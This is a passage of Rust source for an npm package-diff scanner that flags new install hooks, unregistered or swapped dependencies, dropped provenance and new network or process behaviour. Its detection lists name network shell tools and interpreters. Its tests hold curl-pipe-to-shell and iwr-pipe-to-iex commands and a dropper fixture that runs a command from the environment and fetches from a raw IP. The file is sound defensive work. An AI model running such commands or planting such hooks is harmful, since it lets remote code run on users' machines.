//! Analyze an npm package and diff two analyses into findings.

use std::collections::{BTreeMap, BTreeSet, HashMap};

use crate::Error;
use crate::graph;
use crate::js::{self, JsAnalysis};
use crate::model::{
    Capability, Change, Fact, FileStats, Finding, PackageId, Report, Severity, Tier,
};
use crate::npm::{self, DepSource, Hook, Manifest};
use crate::tree::{FileTree, Fnv1a};

/// JS files above this size are not parsed. They are reported as "behavior unknown" when new
/// or changed, so padding a payload past the limit does not hide it.
const MAX_ANALYZED_BYTES: u64 = 32 << 20;

#[derive(Debug, Clone)]
pub struct FileInfo {
    pub hash: u64,
    pub tier: Tier,
    pub reached_from: Vec<String>,
    /// Import chain from an entry file to this one (just this file for entry files; empty if
    /// unreachable).
    pub chain: Vec<String>,
    /// `None` for files turncoat doesn't analyze (non-JS). JS that is too large to parse gets
    /// an analysis with `parsed: false`.
    pub analysis: Option<JsAnalysis>,
    pub size: u64,
}

#[derive(Debug, Clone)]
pub struct PackageAnalysis {
    pub id: PackageId,
    pub hooks: Vec<Hook>,
    /// Real files, plus one pseudo-file per install hook command (see [`hook_key`]).
    pub files: BTreeMap<String, FileInfo>,
    /// name -> (field, range), from package.json.
    pub dependencies: BTreeMap<String, (String, String)>,
    /// Present when the package came from a registry.
    pub registry: Option<RegistryInfo>,
    /// Scripts that look like install hooks but don't run: (name, hook, command).
    pub hook_lookalikes: Vec<(String, String, String)>,
}

/// Facts only the registry knows: who published, and how.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct RegistryInfo {
    pub publisher: Option<String>,
    pub provenance: bool,
}

/// Pseudo-file key under which an install hook's shell command is analyzed.
pub fn hook_key(hook: &str) -> String {
    format!("package.json (scripts.{hook})")
}

pub fn analyze_npm(tree: &FileTree) -> Result<PackageAnalysis, Error> {
    analyze_npm_with(tree, None)
}

pub fn analyze_npm_with(
    tree: &FileTree,
    registry: Option<RegistryInfo>,
) -> Result<PackageAnalysis, Error> {
    let manifest_bytes = tree
        .get("package.json")
        .ok_or_else(|| Error::BadManifest("no package.json at the package root".into()))?;
    let manifest = Manifest::parse(manifest_bytes)?;
    let hooks = npm::hooks(&manifest, tree);
    let hook_lookalikes = npm::hook_lookalikes(&manifest);
    let entries = npm::entry_tiers(&manifest, &hooks, tree);

    let unparsed = || JsAnalysis {
        parsed: false,
        ..JsAnalysis::default()
    };
    let mut analyses: BTreeMap<&str, Option<JsAnalysis>> = tree
        .iter()
        .map(|(path, bytes)| {
            let analysis = js::is_js_path(path).then(|| {
                if bytes.len() as u64 > MAX_ANALYZED_BYTES {
                    unparsed()
                } else {
                    js::analyze(path, &String::from_utf8_lossy(bytes))
                }
            });
            (path, analysis)
        })
        .collect();
    let oversized: BTreeMap<&str, _> = tree.oversized().collect();
    for &path in oversized.keys() {
        analyses.insert(path, js::is_js_path(path).then(unparsed));
    }
    let reach = graph::propagate(
        entries
            .into_iter()
            .map(|(path, e)| (path, (e.tier, e.reached_from)))
            .collect(),
        |path| {
            analyses
                .get(path)
                .and_then(Option::as_ref)
                .map(|a| {
                    a.imports
                        .iter()
                        .filter_map(|spec| npm::resolve_relative(path, spec, tree))
                        .collect()
                })
                .unwrap_or_default()
        },
    );

    let mut files = BTreeMap::new();
    for (path, analysis) in analyses {
        let (tier, reached_from, chain) = match reach.get(path) {
            Some(r) => (
                r.tier,
                r.reached_from.iter().cloned().collect(),
                r.chain.clone(),
            ),
            None => (Tier::Call, Vec::new(), Vec::new()),
        };
        let (size, hash) = match oversized.get(path) {
            Some(o) => (o.size, o.hash),
            None => {
                let bytes = tree.get(path).unwrap_or_default();
                (bytes.len() as u64, Fnv1a::hash(bytes))
            }
        };
        files.insert(
            path.to_string(),
            FileInfo {
                hash,
                tier,
                reached_from,
                chain,
                analysis,
                size,
            },
        );
    }
    for hook in &hooks {
        files.insert(
            hook_key(&hook.name),
            FileInfo {
                hash: Fnv1a::hash(hook.command.as_bytes()),
                tier: hook.tier(),
                reached_from: vec![hook.name.clone()],
                chain: Vec::new(),
                analysis: Some(JsAnalysis {
                    facts: command_facts(&hook.command),
                    parsed: true,
                    ..JsAnalysis::default()
                }),
                size: hook.command.len() as u64,
            },
        );
    }
    Ok(PackageAnalysis {
        id: PackageId {
            name: manifest.name,
            version: manifest.version,
        },
        hook_lookalikes,
        hooks,
        files,
        dependencies: manifest.dependencies,
        registry,
    })
}

/// Shell tools in a hook command that fetch or run remote content.
const NET_TOOLS: &[&str] = &[
    "curl",
    "wget",
    "nc",
    "ncat",
    "invoke-webrequest",
    "iwr",
    "invoke-restmethod",
    "irm",
];

/// Interpreters that run whatever is piped into them.
const SHELLS: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "node",
    "python",
    "python3",
    "perl",
    "ruby",
    "powershell",
    "pwsh",
    "iex",
    "invoke-expression",
];

/// First word of each command that receives a pipe (`a | b` gives `b`; `a || b` is not a pipe).
fn pipe_targets(command: &str) -> Vec<&str> {
    let bytes = command.as_bytes();
    let mut out = Vec::new();
    for (i, &b) in bytes.iter().enumerate() {
        let doubled = (i > 0 && bytes[i - 1] == b'|') || bytes.get(i + 1) == Some(&b'|');
        if b == b'|'
            && !doubled
            && let Some(word) = command[i + 1..].split_whitespace().next()
        {
            out.push(word);
        }
    }
    out
}

fn command_facts(command: &str) -> Vec<Fact> {
    let mut facts = Vec::new();
    let snippet = command.to_string();
    let mut push = |capability, api: String| {
        facts.push(Fact {
            capability,
            api,
            line: 1,
            column: 1,
            snippet: snippet.clone(),
            binding_site: false,
        })
    };
    for token in
        command.split(|c: char| c.is_whitespace() || matches!(c, '&' | '|' | ';' | '(' | ')'))
    {
        let t = token.to_ascii_lowercase();
        let t = t
            .rsplit(['/', '\\'])
            .next()
            .unwrap_or(&t)
            .trim_end_matches(".exe");
        if NET_TOOLS.contains(&t) {
            push(Capability::NetOutbound, t.to_string());
        }
    }
    // `curl ... | sh`: whatever was downloaded gets executed.
    for segment in pipe_targets(command) {
        let tool = segment.to_ascii_lowercase();
        let tool = tool
            .rsplit(['/', '\\'])
            .next()
            .unwrap_or(&tool)
            .trim_end_matches(".exe")
            .to_string();
        if SHELLS.contains(&tool.as_str()) {
            push(Capability::ExecProcess, format!("| {tool}"));
        }
    }
    for host in js::extract_hosts(command) {
        push(Capability::NetHost, host);
    }
    facts
}

pub fn diff_npm(old: &PackageAnalysis, new: &PackageAnalysis) -> Report {
    let mut findings = Vec::new();
    diff_hooks(old, new, &mut findings);
    for look in &new.hook_lookalikes {
        if !old.hook_lookalikes.contains(look) {
            let (name, hook, command) = look;
            findings.push(meta_finding(
                "npm.hook-lookalike.added",
                Severity::Medium,
                Change::Added,
                format!(
                    "New script `{name}` is named like the install hook `{hook}` but with different letter case: npm and yarn match names exactly, so it does not run on install, but it looks intended to"
                ),
                Some(command.clone()),
            ));
        }
    }
    diff_dependencies(old, new, &mut findings);
    diff_registry(old, new, &mut findings);
    let files = diff_files(old, new, &mut findings);
    sort_findings(&mut findings);
    Report {
        ecosystem: "npm",
        old: old.id.clone(),
        new: new.id.clone(),
        files,
        findings,
    }
}

/// Most severe first, then most automatic, then by place.
pub fn sort_findings(findings: &mut [Finding]) {
    findings.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.tier.cmp(&b.tier))
            .then_with(|| a.file.cmp(&b.file))
            .then_with(|| a.line.cmp(&b.line))
    });
}

/// What a dependency the new version adds does on install, as findings against the parent.
///
/// `name` is the dependency's key in package.json, `dep` the version npm would install. Only
/// install-time behavior counts: the dependency's install hooks and the code they reach. Its
/// own dependencies are not followed (one level deep).
///
/// The dependency isn't changing, it is arriving with this behavior, so a finding here is
/// HIGH at most; CRITICAL stays for a package's own code turning on install. A new native
/// build (a known helper command, or `binding.gyp`) is MEDIUM.
pub fn new_dependency_findings(name: &str, dep: &PackageAnalysis) -> Vec<Finding> {
    let empty = PackageAnalysis {
        id: PackageId {
            name: dep.id.name.clone(),
            version: "0.0.0".into(),
        },
        hooks: Vec::new(),
        files: BTreeMap::new(),
        dependencies: BTreeMap::new(),
        registry: None,
        hook_lookalikes: Vec::new(),
    };
    let label = if name == dep.id.name {
        format!("`{name}@{}`", dep.id.version)
    } else {
        format!("`{name}` (`{}@{}`)", dep.id.name, dep.id.version)
    };
    let native_build = |f: &Finding| {
        f.rule == "npm.install-hook.added"
            && (f.file.as_deref() == Some("binding.gyp")
                || f.snippet.as_deref().is_some_and(npm::is_known_build_helper))
    };
    diff_npm(&empty, dep)
        .findings
        .into_iter()
        .filter(|f| {
            f.tier == Some(Tier::Install)
                && f.severity >= Severity::Medium
                && !f.rule.starts_with("npm.dependency.")
        })
        .map(|mut f| {
            f.severity = if native_build(&f) {
                Severity::Medium
            } else {
                f.severity.min(Severity::High)
            };
            f.rule = format!("dependency.{}", f.rule);
            f.message = format!("In new dependency {label}: {}", f.message);
            f.file = f.file.map(|file| format!("node_modules/{name}/{file}"));
            f
        })
        .collect()
}

/// A new dependency npm has taken down for security: the version that adds it was likely
/// published as part of the same attack.
pub fn dependency_taken_down(name: &str, real: &str) -> Finding {
    let which = if name == real {
        format!("`{name}`")
    } else {
        format!("`{name}` (`{real}`)")
    };
    meta_finding(
        "npm.dependency.taken-down",
        Severity::High,
        Change::Added,
        format!(
            "New dependency {which} has been taken down by npm: every version was replaced with the `0.0.1-security` placeholder npm publishes for malicious packages"
        ),
        None,
    )
}

/// A new dependency that could not be looked inside, and why.
pub fn dependency_not_inspected(name: &str, reason: &str) -> Finding {
    meta_finding(
        "npm.dependency.not-inspected",
        Severity::Low,
        Change::Added,
        format!("New dependency `{name}` was not inspected: {reason}"),
        None,
    )
}

fn diff_hooks(old: &PackageAnalysis, new: &PackageAnalysis, out: &mut Vec<Finding>) {
    let old_hooks: HashMap<&str, &Hook> = old.hooks.iter().map(|h| (h.name.as_str(), h)).collect();
    let new_hooks: HashMap<&str, &Hook> = new.hooks.iter().map(|h| (h.name.as_str(), h)).collect();
    for hook in &new.hooks {
        // Routine changes get less than the default severity; anything else stays HIGH.
        let (severity, note) = if hook.git_only {
            (
                Severity::Low,
                " (runs only when installed from git or a local folder)",
            )
        } else if npm::is_known_build_helper(&hook.command) {
            (Severity::Medium, " (a standard native-build helper)")
        } else {
            (Severity::High, "")
        };
        let (rule, change, severity, message) = match old_hooks.get(hook.name.as_str()) {
            None if hook.implicit => (
                "npm.install-hook.added",
                Change::Added,
                // A new native build is a new way to run code on install, helper or not.
                Severity::High,
                "binding.gyp added: npm now runs `node-gyp rebuild` (native build) on install"
                    .to_string(),
            ),
            None if hook.git_only => (
                "npm.install-hook.added",
                Change::Added,
                severity,
                format!("New `{}` script{note}", hook.name),
            ),
            None => (
                "npm.install-hook.added",
                Change::Added,
                severity,
                format!(
                    "New `{}` script runs automatically on `npm install`{note}",
                    hook.name
                ),
            ),
            Some(prev) if prev.command != hook.command => (
                "npm.install-hook.changed",
                Change::Changed,
                severity,
                format!(
                    "`{}` script changed{note} (was: {})",
                    hook.name, prev.command
                ),
            ),
            Some(_) => continue,
        };
        out.push(Finding {
            rule: rule.into(),
            severity,
            change,
            message,
            tier: Some(hook.tier()),
            file: Some(if hook.implicit {
                "binding.gyp".into()
            } else {
                "package.json".into()
            }),
            line: None,
            snippet: Some(hook.command.clone()),
            reached_from: vec![hook.name.clone()],
            via: Vec::new(),
        });
    }
    for hook in &old.hooks {
        if !new_hooks.contains_key(hook.name.as_str()) {
            out.push(Finding {
                rule: "npm.install-hook.removed".into(),
                severity: Severity::Info,
                change: Change::Removed,
                message: format!("`{}` script removed", hook.name),
                tier: Some(Tier::Install),
                file: Some("package.json".into()),
                line: None,
                snippet: Some(hook.command.clone()),
                reached_from: vec![],
                via: Vec::new(),
            });
        }
    }
}

fn meta_finding(
    rule: &str,
    severity: Severity,
    change: Change,
    message: String,
    snippet: Option<String>,
) -> Finding {
    Finding {
        rule: rule.into(),
        severity,
        change,
        message,
        tier: Some(Tier::Install),
        file: Some("package.json".into()),
        line: None,
        snippet,
        reached_from: Vec::new(),
        via: Vec::new(),
    }
}

/// New dependencies get installed, and their own install scripts run, on `npm install`.
fn diff_dependencies(old: &PackageAnalysis, new: &PackageAnalysis, out: &mut Vec<Finding>) {
    for (name, (field, range)) in &new.dependencies {
        let snippet = Some(format!("{field}: \"{name}\": \"{range}\""));
        let source = DepSource::of(range);
        match old.dependencies.get(name) {
            None => {
                let (rule, severity, message) = match &source {
                    s if s.bypasses_registry() => (
                        "npm.dependency.added-unregistered",
                        Severity::High,
                        format!(
                            "New dependency `{name}` comes from {}, not the npm registry: its code skipped the registry entirely, and npm runs its install and build scripts (`prepare`) on `npm install`",
                            s.describe()
                        ),
                    ),
                    DepSource::Alias(real) if real != name => (
                        "npm.dependency.added",
                        Severity::Medium,
                        format!(
                            "New dependency `{name}`, which is really the package `{real}`: installed on `npm install` (its install scripts, if any, run too)"
                        ),
                    ),
                    DepSource::Local => (
                        "npm.dependency.added",
                        Severity::Medium,
                        format!(
                            "New dependency `{name}` from a local path: it only installs if that path exists on the installing machine"
                        ),
                    ),
                    _ => (
                        "npm.dependency.added",
                        Severity::Medium,
                        format!(
                            "New dependency `{name}`: installed on `npm install` (its install scripts, if any, run too)"
                        ),
                    ),
                };
                out.push(meta_finding(
                    rule,
                    severity,
                    Change::Added,
                    message,
                    snippet,
                ));
            }
            Some((old_field, old_range)) if old_range != range || old_field != field => {
                let old_source = DepSource::of(old_range);
                let was = format!("was {old_field} \"{old_range}\"");
                let (rule, severity, message) = match (&old_source, &source) {
                    (o, n) if n.bypasses_registry() && !o.bypasses_registry() => (
                        "npm.dependency.now-unregistered",
                        Severity::High,
                        format!(
                            "Dependency `{name}` now comes from {}, not the npm registry ({was}): npm runs its install and build scripts on `npm install`",
                            n.describe()
                        ),
                    ),
                    (o, DepSource::Alias(real)) if real != name && o != &source => (
                        "npm.dependency.swapped",
                        Severity::High,
                        format!(
                            "Dependency `{name}` now installs a different package, `{real}`, under its name ({was})"
                        ),
                    ),
                    (o, n) if n.bypasses_registry() && o == n => (
                        "npm.dependency.changed",
                        Severity::Medium,
                        format!(
                            "Dependency `{name}` points to a different revision of {} ({was})",
                            n.describe()
                        ),
                    ),
                    _ => (
                        "npm.dependency.changed",
                        Severity::Info,
                        format!("Dependency `{name}` changed ({was})"),
                    ),
                };
                out.push(meta_finding(
                    rule,
                    severity,
                    Change::Changed,
                    message,
                    snippet,
                ))
            }
            Some(_) => {}
        }
    }
    for (name, (field, range)) in &old.dependencies {
        if !new.dependencies.contains_key(name) {
            out.push(meta_finding(
                "npm.dependency.removed",
                Severity::Info,
                Change::Removed,
                format!("Dependency `{name}` removed"),
                Some(format!("{field}: \"{name}\": \"{range}\"")),
            ));
        }
    }
}

/// Publisher and provenance changes. Only meaningful when both versions came from a registry.
fn diff_registry(old: &PackageAnalysis, new: &PackageAnalysis, out: &mut Vec<Finding>) {
    let (Some(o), Some(n)) = (&old.registry, &new.registry) else {
        return;
    };
    if o.provenance && !n.provenance {
        out.push(meta_finding(
            "npm.provenance.dropped",
            Severity::High,
            Change::Removed,
            "Provenance attestation dropped: the previous version was built and attested by CI, this one was not (typical of a publish with a stolen token)".into(),
            None,
        ));
    } else if !o.provenance && n.provenance {
        out.push(meta_finding(
            "npm.provenance.added",
            Severity::Info,
            Change::Added,
            "Now published with a provenance attestation".into(),
            None,
        ));
    }
    if let (Some(op), Some(np)) = (&o.publisher, &n.publisher)
        && op != np
    {
        out.push(meta_finding(
            "npm.publisher.changed",
            Severity::Medium,
            Change::Changed,
            format!("Published by a different npm account: `{np}` (previous version: `{op}`)"),
            None,
        ));
    }
}

type Key = (Capability, String);

fn keys(info: &FileInfo) -> BTreeSet<Key> {
    info.analysis
        .iter()
        .flat_map(|a| a.facts.iter().map(|f| (f.capability, f.api.clone())))
        .collect()
}

/// The module a behavior is called through (`https` for `https.get`, `axios` for `axios()`), for
/// network, process and dynamic-code behaviors. A package that already used a module for a
/// capability gains nothing new by calling another function of it (`https.get` to
/// `https.request`): it could have kept the old one and stayed just as quiet. Global names
/// (`fetch`, `eval`), hosts and computed access (`cp[name]`, which hides the function) have none.
fn family(capability: Capability, api: &str) -> Option<&str> {
    if !matches!(
        capability,
        Capability::NetOutbound | Capability::ExecProcess | Capability::CodeDynamic
    ) || api.contains('<')
    {
        return None;
    }
    api.strip_suffix("()")
        .or_else(|| api.rsplit_once('.').map(|(module, _)| module))
}

/// Most automatic tier at which each module family appears in the package, with one of its
/// behaviors there as an example.
fn family_index(p: &PackageAnalysis) -> HashMap<(Capability, String), (Tier, String)> {
    let mut idx: HashMap<(Capability, String), (Tier, String)> = HashMap::new();
    for info in p.files.values() {
        for (capability, api) in keys(info) {
            let Some(module) = family(capability, &api) else {
                continue;
            };
            let slot = idx
                .entry((capability, module.to_string()))
                .or_insert((info.tier, api.clone()));
            if info.tier < slot.0 || (info.tier == slot.0 && api < slot.1) {
                *slot = (info.tier, api);
            }
        }
    }
    idx
}

/// Most automatic tier at which each behavior appears anywhere in the package.
fn package_index(p: &PackageAnalysis) -> HashMap<Key, Tier> {
    let mut idx: HashMap<Key, Tier> = HashMap::new();
    for info in p.files.values() {
        for key in keys(info) {
            idx.entry(key)
                .and_modify(|t| *t = (*t).min(info.tier))
                .or_insert(info.tier);
        }
    }
    idx
}

fn diff_files(old: &PackageAnalysis, new: &PackageAnalysis, out: &mut Vec<Finding>) -> FileStats {
    let mut stats = FileStats::default();
    let old_index = package_index(old);
    let new_index = package_index(new);
    let old_families = family_index(old);
    let new_families = family_index(new);
    let is_pseudo = |p: &str| p.starts_with("package.json (");

    for (path, info) in &new.files {
        let prev = old.files.get(path);
        match prev {
            None if !is_pseudo(path) => stats.added += 1,
            Some(p) if p.hash != info.hash && !is_pseudo(path) => stats.changed += 1,
            _ => {}
        }
        // An unchanged file can still matter if its tier changed (e.g. a hook now runs it).
        if let Some(p) = prev
            && p.hash == info.hash
            && p.tier == info.tier
        {
            continue;
        }
        let Some(analysis) = &info.analysis else {
            continue;
        };
        let display_file = if is_pseudo(path) {
            "package.json".to_string()
        } else {
            path.clone()
        };

        if !analysis.parsed {
            let was_parsed = prev
                .and_then(|p| p.analysis.as_ref())
                .is_none_or(|a| a.parsed);
            if was_parsed {
                out.push(Finding {
                    rule: "js.unparsed".into(),
                    severity: match info.tier {
                        Tier::Install => Severity::High,
                        Tier::Import => Severity::Medium,
                        Tier::Call => Severity::Low,
                    },
                    change: Change::Added,
                    message: if info.size > MAX_ANALYZED_BYTES {
                        format!(
                            "File is too large to analyze ({} MiB); its behavior is unknown",
                            info.size >> 20
                        )
                    } else {
                        "File could not be parsed; its behavior is unknown".into()
                    },
                    tier: Some(info.tier),
                    file: Some(display_file.clone()),
                    line: None,
                    snippet: None,
                    reached_from: info.reached_from.clone(),
                    via: via_of(info),
                });
            }
            continue;
        }

        // Behaviors the same file already had at the same or a more automatic tier are not new.
        let prev_keys: BTreeSet<Key> = prev
            .filter(|p| p.tier <= info.tier)
            .map(keys)
            .unwrap_or_default();
        let mut seen: BTreeSet<Key> = BTreeSet::new();
        let mut facts: Vec<&Fact> = analysis.facts.iter().collect();
        // Evidence prefers where code is used over where it is imported.
        facts.sort_by_key(|f| (f.binding_site, f.line, f.column));
        for fact in facts {
            let key: Key = (fact.capability, fact.api.clone());
            if prev_keys.contains(&key) || !seen.insert(key.clone()) {
                continue;
            }
            let same_module = family(fact.capability, &fact.api)
                .and_then(|m| old_families.get(&(fact.capability, m.to_string())))
                .filter(|(t, _)| *t <= info.tier);
            let (change, severity, rule) = match (old_index.get(&key), same_module) {
                (Some(&t), _) if t <= info.tier => {
                    (Change::Moved, Severity::Info, "behavior.moved")
                }
                (_, Some(_)) => (Change::Changed, Severity::Info, "behavior.changed"),
                _ => (
                    Change::Added,
                    severity_for(fact.capability, info.tier),
                    "behavior.added",
                ),
            };
            let message = match (change, same_module) {
                (Change::Changed, Some((_, before))) => format!(
                    "Now calls {} where the old version called {before}; it already {}",
                    fact.api,
                    verb(fact.capability)
                ),
                _ => message_for(fact, info.tier, change),
            };
            out.push(Finding {
                rule: format!("{rule}.{}", fact.capability),
                severity,
                change,
                message,
                tier: Some(info.tier),
                file: Some(display_file.clone()),
                line: (!is_pseudo(path)).then_some(fact.line),
                snippet: Some(fact.snippet.clone()),
                reached_from: info.reached_from.clone(),
                via: via_of(info),
            });
        }
    }

    for (path, info) in &old.files {
        if !new.files.contains_key(path) && !is_pseudo(path) {
            stats.removed += 1;
        }
        let new_keys = new.files.get(path).map(keys).unwrap_or_default();
        for key in keys(info) {
            // A function swapped for another of the same module is reported where it is used.
            let swapped = family(key.0, &key.1)
                .is_some_and(|m| new_families.contains_key(&(key.0, m.to_string())));
            if !new_keys.contains(&key) && !new_index.contains_key(&key) && !swapped {
                out.push(Finding {
                    rule: format!("behavior.removed.{}", key.0),
                    severity: Severity::Info,
                    change: Change::Removed,
                    message: format!("No longer {} ({})", verb(key.0), key.1),
                    tier: Some(info.tier),
                    file: Some(if is_pseudo(path) {
                        "package.json".into()
                    } else {
                        path.clone()
                    }),
                    line: None,
                    snippet: None,
                    reached_from: vec![],
                    via: Vec::new(),
                });
            }
        }
    }
    stats
}

/// The import chain to show as evidence: only when the file isn't itself the entry file.
fn via_of(info: &FileInfo) -> Vec<String> {
    if info.chain.len() > 1 {
        info.chain.clone()
    } else {
        Vec::new()
    }
}

/// Severity of a newly added behavior, by capability and how automatically it runs.
/// Newly obfuscated code is HIGH even when nothing calls it automatically: legitimate updates
/// almost never start shipping obfuscator output (0 of 904 clean updates in the eval), and
/// browser payloads are often loaded from a bundle no entry point reaches (`@coveops/abi`).
pub fn severity_for(cap: Capability, tier: Tier) -> Severity {
    match (tier, cap) {
        (Tier::Install, Capability::NetHost) => Severity::High,
        (Tier::Install, _) => Severity::Critical,
        (Tier::Import, Capability::NetHost) => Severity::Medium,
        (Tier::Import, _) => Severity::High,
        (Tier::Call, Capability::NetHost) => Severity::Info,
        (Tier::Call, Capability::CodeObfuscated) => Severity::High,
        (Tier::Call, _) => Severity::Medium,
    }
}

fn verb(cap: Capability) -> &'static str {
    match cap {
        Capability::NetOutbound => "makes network requests",
        Capability::NetHost => "references host",
        Capability::ExecProcess => "starts processes",
        Capability::CodeDynamic => "runs dynamically built code",
        Capability::CodeObfuscated => "hides what it does",
        Capability::NetSend => "sends data to a hardcoded host",
    }
}

fn message_for(fact: &Fact, tier: Tier, change: Change) -> String {
    let when = match tier {
        Tier::Install => "Install-time code",
        Tier::Import => "Code that runs on import",
        Tier::Call => "Code",
    };
    match change {
        Change::Moved => format!(
            "Moved here: {} ({}); the old version had this in another file",
            verb(fact.capability),
            fact.api
        ),
        _ => format!("{when} now {} ({})", verb(fact.capability), fact.api),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn hook_command_facts() {
        let f = command_facts("curl -s https://get.example.invalid/x.sh | sh");
        let got: Vec<_> = f
            .iter()
            .map(|f| format!("{} {}", f.capability, f.api))
            .collect();
        assert_eq!(
            got,
            vec![
                "net.outbound curl",
                "exec.process | sh",
                "net.host get.example.invalid"
            ]
        );
    }

    #[test]
    fn pipes_but_not_or() {
        assert_eq!(pipe_targets("a | sh -s && b || node x"), vec!["sh"]);
        assert_eq!(pipe_targets("iwr https://x | iex"), vec!["iex"]);
        assert!(pipe_targets("test -f x || exit 0").is_empty());
    }

    fn pkg(manifest: &str, registry: Option<RegistryInfo>) -> PackageAnalysis {
        let mut tree = FileTree::new();
        tree.insert("package.json", manifest.as_bytes().to_vec());
        analyze_npm_with(&tree, registry).unwrap()
    }

    fn rules(r: &Report) -> Vec<String> {
        r.findings
            .iter()
            .map(|f| format!("{} {}", f.severity, f.rule))
            .collect()
    }

    #[test]
    fn unregistered_and_swapped_dependencies() {
        let old = pkg(
            r#"{"name":"a","version":"1.0.0","dependencies":{"lodash":"^4.17.0","pinned":"u/r#aaa","x":"^1"}}"#,
            None,
        );
        let new = pkg(
            r#"{"name":"a","version":"1.0.1",
                "dependencies":{"lodash":"npm:lodahs@4.17.21","pinned":"u/r#bbb","x":"github:u/x#c0ffee"},
                "optionalDependencies":{"@t/setup":"github:t/router#79ac49e","tar":"https://example.invalid/t.tgz",
                    "here":"file:../here","plain":"^2"}}"#,
            None,
        );
        let mut got: Vec<String> = diff_npm(&old, &new)
            .findings
            .iter()
            .map(|f| {
                format!(
                    "{} {} {}",
                    f.severity,
                    f.rule,
                    f.snippet.as_deref().unwrap_or("")
                )
            })
            .collect();
        got.sort();
        assert_eq!(
            got,
            vec![
                r#"HIGH npm.dependency.added-unregistered optionalDependencies: "@t/setup": "github:t/router#79ac49e""#,
                r#"HIGH npm.dependency.added-unregistered optionalDependencies: "tar": "https://example.invalid/t.tgz""#,
                r#"HIGH npm.dependency.now-unregistered dependencies: "x": "github:u/x#c0ffee""#,
                r#"HIGH npm.dependency.swapped dependencies: "lodash": "npm:lodahs@4.17.21""#,
                r#"MEDIUM npm.dependency.added optionalDependencies: "here": "file:../here""#,
                r#"MEDIUM npm.dependency.added optionalDependencies: "plain": "^2""#,
                r#"MEDIUM npm.dependency.changed dependencies: "pinned": "u/r#bbb""#,
            ]
        );
    }

    #[test]
    fn new_dependency_install_behavior() {
        let dep = |manifest: &str, files: &[(&str, &str)]| {
            let mut tree = FileTree::new();
            tree.insert("package.json", manifest.as_bytes().to_vec());
            for (path, src) in files {
                tree.insert(*path, src.as_bytes().to_vec());
            }
            analyze_npm(&tree).unwrap()
        };
        let show = |fs: &[Finding]| {
            fs.iter()
                .map(|f| {
                    format!(
                        "{} {} {}",
                        f.severity,
                        f.rule,
                        f.file.as_deref().unwrap_or("-")
                    )
                })
                .collect::<Vec<_>>()
        };

        // A dropper: install hook plus the code it runs. Nothing above HIGH; import-time code
        // (index.js) and the dependency's own dependencies are not reported.
        let dropper = dep(
            r#"{"name":"easy-day-js","version":"1.11.22","main":"index.js",
                "scripts":{"postinstall":"node setup.cjs"},"dependencies":{"x":"^1"}}"#,
            &[
                (
                    "setup.cjs",
                    "require('child_process').exec(process.env.CMD); fetch('http://23.254.164.92/p')",
                ),
                ("index.js", "fetch('https://elsewhere.example')"),
            ],
        );
        let fs = new_dependency_findings("easy-day-js", &dropper);
        let mut got = show(&fs);
        got.sort();
        assert_eq!(
            got,
            [
                "HIGH dependency.behavior.added.exec.process node_modules/easy-day-js/setup.cjs",
                "HIGH dependency.behavior.added.net.host node_modules/easy-day-js/setup.cjs",
                "HIGH dependency.behavior.added.net.outbound node_modules/easy-day-js/setup.cjs",
                "HIGH dependency.npm.install-hook.added node_modules/easy-day-js/package.json",
            ],
            "{fs:#?}"
        );
        assert!(
            fs.iter().all(|f| f
                .message
                .starts_with("In new dependency `easy-day-js@1.11.22`: ")),
            "{fs:#?}"
        );

        // Under an alias, both names are shown.
        let fs = new_dependency_findings("dayjs", &dropper);
        assert!(
            fs[0]
                .message
                .starts_with("In new dependency `dayjs` (`easy-day-js@1.11.22`): "),
            "{fs:#?}"
        );

        // Native builds by the standard helpers are worth a look, not an alarm.
        let helper = dep(
            r#"{"name":"n","version":"1.0.0","scripts":{"install":"node-gyp-build"}}"#,
            &[],
        );
        assert_eq!(
            show(&new_dependency_findings("n", &helper)),
            ["MEDIUM dependency.npm.install-hook.added node_modules/n/package.json"]
        );
        let gyp = dep(
            r#"{"name":"g","version":"1.0.0"}"#,
            &[("binding.gyp", "{}")],
        );
        assert_eq!(
            show(&new_dependency_findings("g", &gyp)),
            ["MEDIUM dependency.npm.install-hook.added node_modules/g/binding.gyp"]
        );

        // No install hooks: nothing runs on install, nothing to report.
        let plain = dep(
            r#"{"name":"p","version":"1.0.0","main":"index.js","scripts":{"prepare":"curl x | sh"}}"#,
            &[("index.js", "require('child_process').exec('ls')")],
        );
        assert!(new_dependency_findings("p", &plain).is_empty());
    }

    #[test]
    fn oversized_files_are_reported_not_hidden() {
        use crate::tree::Oversized;
        let manifest = r#"{"name":"a","version":"1.0.0","main":"index.js",
            "scripts":{"preinstall":"node payload.js"}}"#;
        let mut old_tree = FileTree::new();
        old_tree.insert("package.json", manifest.replace("\"preinstall\"", "\"x\""));
        old_tree.insert("index.js", "module.exports = 1;");
        old_tree.insert_oversized(
            "vendor/blob.bin",
            Oversized {
                size: 70 << 20,
                hash: 1,
            },
        );
        let mut new_tree = FileTree::new();
        new_tree.insert("package.json", manifest);
        new_tree.insert("index.js", "module.exports = 1;");
        // Install-time payload padded past every limit: must not disappear.
        new_tree.insert_oversized(
            "payload.js",
            Oversized {
                size: 90 << 20,
                hash: 2,
            },
        );
        // A changed non-JS binary is counted but (like any binary in v1) not analyzed.
        new_tree.insert_oversized(
            "vendor/blob.bin",
            Oversized {
                size: 71 << 20,
                hash: 3,
            },
        );
        let report = diff_npm(
            &analyze_npm(&old_tree).unwrap(),
            &analyze_npm(&new_tree).unwrap(),
        );
        let unparsed: Vec<_> = report
            .findings
            .iter()
            .filter(|f| f.rule == "js.unparsed")
            .collect();
        assert_eq!(unparsed.len(), 1, "{:?}", report.findings);
        assert_eq!(unparsed[0].file.as_deref(), Some("payload.js"));
        assert_eq!(unparsed[0].severity, Severity::High);
        assert_eq!(unparsed[0].tier, Some(Tier::Install));
        assert!(
            unparsed[0]
                .message
                .contains("too large to analyze (90 MiB)")
        );
        assert_eq!(report.files.added, 1); // payload.js
        assert_eq!(report.files.changed, 2); // package.json, vendor/blob.bin
    }

    #[test]
    fn dependency_changes() {
        let old = pkg(
            r#"{"name":"a","version":"1.0.0","dependencies":{"keep":"^1","bump":"^1","gone":"1"}}"#,
            None,
        );
        let new = pkg(
            r#"{"name":"a","version":"1.0.1","dependencies":{"keep":"^1","bump":"^2"},
